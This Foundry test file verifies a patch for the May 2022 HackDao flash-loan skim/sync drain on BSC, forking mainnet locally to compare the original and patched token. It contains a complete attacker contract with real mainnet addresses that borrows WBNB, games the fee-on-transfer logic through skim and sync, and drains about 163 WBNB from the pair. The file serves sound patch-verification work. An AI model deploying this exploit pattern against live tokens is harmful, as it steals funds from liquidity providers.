// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the HackDao (BSC, May 2022) skim/sync drain.
//
// The fix (patch/fix.diff): Hackerdao's _transfer no longer debits an extra 12% fee from
// the sender's remaining balance when the recipient is uniswapV2Pair (the HackDao/USDT
// pair). Every taxed transfer now credits `amount - fee` and takes exactly `amount` from
// the sender. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Token.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-05-HackDao_exp --match-path test/HackDao_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairP {
    function getReserves() external view returns (uint112, uint112, uint32);
    function skim(address to) external;
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVMP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

address constant HACKDAO = 0x94e06c77b02Ade8341489Ab9A23451F68c13eC1C;
address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;
address constant PAIR1 = 0xcd4CDAa8e96ad88D82EABDdAe6b9857c010f4Ef2; // HackDao/WBNB (victim)
address constant PAIR2 = 0xbdB426A2FC2584c2D43dba5A7aB11763DFAe0225; // HackDao/USDT = token's uniswapV2Pair
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;

/// The DeFiHackLabs attack from test/HackDao_exp.sol (same calls, same amounts), moved
/// into its own contract so it can run against both versions.
contract HackDaoAttacker {
    function run() external {
        IERC20P(WBNB_ADDR).approve(ROUTER, type(uint256).max);
        IERC20P(HACKDAO).approve(ROUTER, type(uint256).max);
        IDVMP(DODO).flashLoan(1900 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = WBNB_ADDR;
        path[1] = HACKDAO;
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20P(WBNB_ADDR).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        IERC20P(HACKDAO).transfer(PAIR1, IERC20P(HACKDAO).balanceOf(address(this)));
        IPairP(PAIR1).skim(PAIR2);
        IPairP(PAIR1).sync();
        IPairP(PAIR2).skim(PAIR1);
        (uint256 reserve0, uint256 reserve1,) = IPairP(PAIR1).getReserves();
        uint256 amountin = IERC20P(HACKDAO).balanceOf(PAIR1) - reserve0;
        uint256 amountout = amountin * 9975 * reserve1 / (reserve0 * 10_000 + amountin * 9975);
        IPairP(PAIR1).swap(0, amountout, address(this), "");
        IERC20P(WBNB_ADDR).transfer(DODO, 1900 * 1e18);
    }
}

contract HackDaoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x94e06c77b02ade8341489ab9a23451f68c13ec1c.hex";
    IERC20P constant HD = IERC20P(HACKDAO);
    IERC20P constant WBNB = IERC20P(WBNB_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 18_073_756);
        vm.label(HACKDAO, "Hackerdao");
        vm.label(PAIR1, "HackDao/WBNB pair");
        vm.label(PAIR2, "HackDao/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(HACKDAO, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (HackDaoAttacker) {
        return new HackDaoAttacker{salt: bytes32(uint256(0xbad))}();
    }

    /// Control: on the original token the attack drains the WBNB pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(PAIR1);
        HackDaoAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(PAIR1), 18);
        assertEq(profit, 163_673_482_526_496_579_211, "attacker keeps ~163.67 WBNB");
        assertLt(WBNB.balanceOf(PAIR1), pairWbnbBefore - 160 ether, "pair drained");
    }

    /// Patched: the same attack cannot repay its flash loan; the pair keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(PAIR1);
        uint256 pairHdBefore = HD.balanceOf(PAIR1);
        (uint112 r0Before, uint112 r1Before,) = IPairP(PAIR1).getReserves();
        HackDaoAttacker attacker = _newAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPairP(PAIR1).getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(PAIR1), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "no WBNB for the attacker");
        assertEq(WBNB.balanceOf(PAIR1), pairWbnbBefore, "pair WBNB unchanged");
        assertEq(HD.balanceOf(PAIR1), pairHdBefore, "pair HackDao unchanged");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
    }

    /// Patched, step by step: buy, re-inject, skim to the USDT pair. The skim now leaves the
    /// WBNB pair exactly at its reserve, so sync() changes nothing and the final sell returns
    /// less WBNB than the 1,900 WBNB the attacker put in.
    function test_patched_skimLeavesReserveIntact() public {
        _applyPatch();
        address eve = makeAddr("eve");
        deal(WBNB_ADDR, eve, 1900 ether);
        vm.startPrank(eve);
        WBNB.approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WBNB_ADDR;
        path[1] = HACKDAO;
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(1900 ether, 0, path, eve, block.timestamp);
        HD.transfer(PAIR1, HD.balanceOf(eve));
        vm.stopPrank();

        (uint112 r0,,) = IPairP(PAIR1).getReserves();
        uint256 excess = HD.balanceOf(PAIR1) - r0;
        uint256 pair2Before = HD.balanceOf(PAIR2);
        IPairP(PAIR1).skim(PAIR2);
        emit log_named_decimal_uint("patched: excess skimmed to the USDT pair", excess, 18);
        emit log_named_decimal_uint("patched: WBNB pair HackDao balance after skim", HD.balanceOf(PAIR1), 18);
        emit log_named_decimal_uint("patched: WBNB pair reserve0", r0, 18);
        assertEq(HD.balanceOf(PAIR1), r0, "skim costs the pair exactly the excess");
        assertEq(HD.balanceOf(PAIR2) - pair2Before, excess - excess * 12 / 100, "USDT pair credited amount - 12% fee");

        IPairP(PAIR1).sync();
        (uint112 r0Synced,,) = IPairP(PAIR1).getReserves();
        assertEq(r0Synced, r0, "sync() has nothing to collapse");

        IPairP(PAIR2).skim(PAIR1);
        (uint256 reserve0, uint256 reserve1,) = IPairP(PAIR1).getReserves();
        uint256 amountin = HD.balanceOf(PAIR1) - reserve0;
        uint256 amountout = amountin * 9975 * reserve1 / (reserve0 * 10_000 + amountin * 9975);
        IPairP(PAIR1).swap(0, amountout, eve, "");
        emit log_named_decimal_uint("patched: WBNB back from the final sell", WBNB.balanceOf(eve), 18);
        assertLt(WBNB.balanceOf(eve), 1900 ether, "the round trip loses money");
    }

    /// Patched: an ordinary holder still buys and sells through the router; a sell to
    /// uniswapV2Pair takes exactly `amount` from the seller and credits the pair 88%.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(WBNB_ADDR, alice, 10 ether);
        vm.startPrank(alice);
        WBNB.approve(ROUTER, type(uint256).max);
        HD.approve(ROUTER, type(uint256).max);
        address[] memory buy = new address[](2);
        buy[0] = WBNB_ADDR;
        buy[1] = HACKDAO;
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(10 ether, 0, buy, alice, block.timestamp);
        uint256 bought = HD.balanceOf(alice);
        assertGt(bought, 0, "alice bought HackDao");

        uint256 sellAmount = bought / 2;
        uint256 pair2Before = HD.balanceOf(PAIR2);
        address[] memory sell = new address[](2);
        sell[0] = HACKDAO;
        sell[1] = USDT_ADDR;
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, sell, alice, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("alice HackDao bought for 10 WBNB", bought, 18);
        emit log_named_decimal_uint("alice USDT from selling half", IERC20P(USDT_ADDR).balanceOf(alice), 18);
        assertEq(HD.balanceOf(alice), bought - sellAmount, "seller debited exactly the amount");
        assertEq(HD.balanceOf(PAIR2) - pair2Before, sellAmount - sellAmount * 12 / 100, "pair credited amount - 12% fee");
        assertGt(IERC20P(USDT_ADDR).balanceOf(alice), 0, "alice received USDT");
    }
}
